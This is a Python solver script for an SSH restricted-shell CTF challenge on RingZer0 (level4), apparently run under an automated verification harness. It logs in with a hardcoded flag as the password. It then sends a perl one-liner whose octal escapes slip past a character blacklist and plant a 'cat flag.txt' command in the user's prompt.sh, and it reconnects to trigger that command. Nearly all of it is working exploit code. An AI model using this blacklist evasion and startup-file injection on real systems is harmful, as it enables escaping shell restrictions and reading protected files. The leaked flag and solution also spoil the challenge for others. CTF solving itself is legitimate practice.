#!/usr/bin/env python3
import os
import re
import sys
import time

import paramiko


HOST = "challenges.ringzer0ctf.com"
PORT = 10221
USER = "level4"
PASSWORD = "FLAG-s9wXyc9WKx1X6N9G68fCR0M78sx09D3j"
FLAG_RE = re.compile(r"FLAG-[A-Za-z0-9_-]+")


def read_some(chan, seconds=1.0):
    end = time.time() + seconds
    chunks = []
    while time.time() < end:
        while chan.recv_ready():
            chunks.append(chan.recv(8192).decode("utf-8", "replace"))
            end = time.time() + 0.25
        time.sleep(0.05)
    return "".join(chunks)


def connect_shell():
    client = paramiko.SSHClient()
    client.set_missing_host_key_policy(paramiko.AutoAddPolicy())
    client.connect(
        HOST,
        port=PORT,
        username=USER,
        password=PASSWORD,
        look_for_keys=False,
        allow_agent=False,
        timeout=20,
        auth_timeout=20,
        banner_timeout=20,
    )
    chan = client.invoke_shell(term="vt100", width=180, height=60)
    return client, chan


def main():
    nonce = os.environ.get("VERIFY_NONCE", "NO_NONCE")
    payload = (
        r"perl -e "
        r"open(F,qq(\076\057home\057level4\057prompt.\163h));"
        r"print(F,qq(\143at\040\057home\057level4\057flag.txt\012))"
    )
    if re.search(r"[bdksc'/<>&$]", payload):
        print(f"blocked char in payload: {payload}", file=sys.stderr)
        return 2

    client, chan = connect_shell()
    transcript = [f"NONCE={nonce}\n", read_some(chan, 4.5)]
    chan.send(payload + "\n")
    transcript.append(f"\n$ {payload}\n")
    transcript.append(read_some(chan, 1.5))
    chan.close()
    client.close()

    client, chan = connect_shell()
    transcript.append("\n===== RECONNECT =====\n")
    transcript.append(read_some(chan, 8.0))
    chan.close()
    client.close()

    text = "".join(transcript)
    sys.stdout.write(text)
    flags = FLAG_RE.findall(text)
    if not flags:
        print("NO_FLAG")
        return 1
    print(f"LEVEL4_FLAG={flags[-1]}")
    print(f"NONCE_ECHO={nonce}")
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
